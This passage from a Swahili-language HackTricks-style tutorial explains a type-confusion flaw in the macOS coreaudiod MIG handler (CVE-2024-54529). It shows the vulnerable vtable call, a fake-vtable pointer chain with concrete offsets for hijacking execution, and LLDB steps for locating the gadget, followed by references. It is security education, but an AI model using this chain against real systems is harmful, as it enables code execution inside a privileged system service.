## <span class="translation-source-anchor" id="mig-handler-type-confusion---fake-vtable-pointer-chain-hijack"></span>Mkanganyiko wa aina katika handler ya MIG -> kuteka mnyororo wa pointer kupitia vtable bandia

Ikiwa handler ya MIG **inachukua object ya C++ kwa kutumia ID iliyotolewa kwenye ujumbe wa Mach** (kwa mfano, kutoka Object Map ya ndani) kisha **inadhania kuwa ni ya aina mahususi bila kuthibitisha aina yake halisi ya dynamic**, miito ya virtual inayofuata inaweza kuelekezwa kupitia pointer zinazodhibitiwa na mshambuliaji. Katika `coreaudiod`, huduma yake ya `com.apple.audio.audiohald` (CVE-2024-54529), `_XIOContext_Fetch_Workgroup_Port` ilitumia `HALS_Object` iliyopatikana kana kwamba ni `ioct` na kutekeleza mwito wa vtable kupitia:<sup>[[9]](#references)</sup>

```asm
mov rax, qword ptr [rdi]
call qword ptr [rax + 0x168]  ; indirect call through vtable slot
```

Kwa kuwa `rax` hutokana na **ufuatiliaji wa viashiria mara nyingi**, kuitumia kunahitaji mfuatano wa viashiria uliopangwa badala ya kubatilisha thamani moja tu. Mpangilio mmoja unaofanya kazi ni huu:

1. Katika **kipengee cha heap kilichochanganywa** (kinachochukuliwa kuwa `ioct`), weka **kiashiria kwenye +0x68** kinachoelekeza kwenye kumbukumbu inayodhibitiwa na mshambuliaji.
2. Katika kumbukumbu hiyo inayodhibitiwa, weka **kiashiria kwenye +0x0** kinachoelekeza kwenye **vtable bandia**.
3. Katika vtable bandia, andika **anwani lengwa ya mwito kwenye +0x168**, ili kishughulikiaji kirukie msimbo uliochaguliwa na mshambuliaji kinapofuata kiashiria cha `[rax+0x168]`.

Kwa dhana:

```
HALS_Object + 0x68  -> controlled_object
*(controlled_object + 0x0) -> fake_vtable
*(fake_vtable + 0x168)     -> RIP target
```

### <span class="translation-source-anchor" id="lldb-triage-to-anchor-the-gadget"></span>Uchunguzi wa awali wa LLDB ili kubainisha mahali pa gadget

1. **Weka breakpoint kwenye handler inayosababisha hitilafu** (au `mach_msg`/`dispatch_mig_server`) na usababishe programu ivunjike ili kuthibitisha mfuatano wa dispatch (`HALB_MIGServer_server -> dispatch_mig_server -> _XIOContext_Fetch_Workgroup_Port`).
2. Katika frame ya programu iliyovunjika, fanya disassembly ili kubaini **offset ya nafasi ya mwito usio wa moja kwa moja** (`call qword ptr [rax + 0x168]`).
3. Kagua registers na kumbukumbu ili kuthibitisha `rdi` (object ya msingi) na `rax` (pointer ya vtable) zinatoka wapi, na kama offset zilizo hapo juu zinaweza kufikiwa kwa data inayodhibitiwa.
4. Tumia ramani ya offset kupanga heap katika mfuatano wa **0x68 -> 0x0 -> 0x168** na kubadilisha mkanganyiko wa aina kuwa utekaji wa mtiririko wa utekelezaji unaotegemeka ndani ya huduma ya Mach.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Mach Ports – Nyaraka za Darling](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)
- [2] [Kuingiza code kwenye macOS – knight.sc](https://knight.sc/malware/2019/03/15/code-injection-on-macos.html)
- [3] [knightsc/inject.c – kuingiza dylib kwa dlopen kwenye task ya Mach ya mbali (Gist)](https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a)
- [4] [Msizungumze wote kwa wakati mmoja: Kupandisha marupurupu kwenye macOS kwa kughushi audit token – Sector 7](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)
- [5] [XNU — `osfmk/mach/message.h` (miundo na flags za ujumbe wa Mach)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/message.h)
- [6] [XNU — `osfmk/mach/mach_port.defs` (kiolesura cha MIG cha kushughulikia ports)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/mach_port.defs)
- [7] [XNU — `osfmk/mach/task.defs` (`task_for_pid`, operesheni za ports za thread/task)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/task.defs)
- [8] [task_get_special_port – mwongozo wa MIT Darwin XNU](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html)
- [9] [Project Zero – Sound Barrier 2](https://projectzero.google/2026/01/sound-barrier-2.html)
- [10] [Kuhusu udhaifu wa ufikiaji wa kumbukumbu ya kernel kupitia processor_set_tasks() – reverse.put.as](https://reverse.put.as/2014/05/05/about-the-processor_set_tasks-access-to-kernel-memory-vulnerability/)
- [11] [XNU — `osfmk/ipc/ipc_port.h` (haki za ports na utendaji wake wa ndani)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/ipc/ipc_port.h)

{{#include ../../../../banners/hacktricks-training.md}}
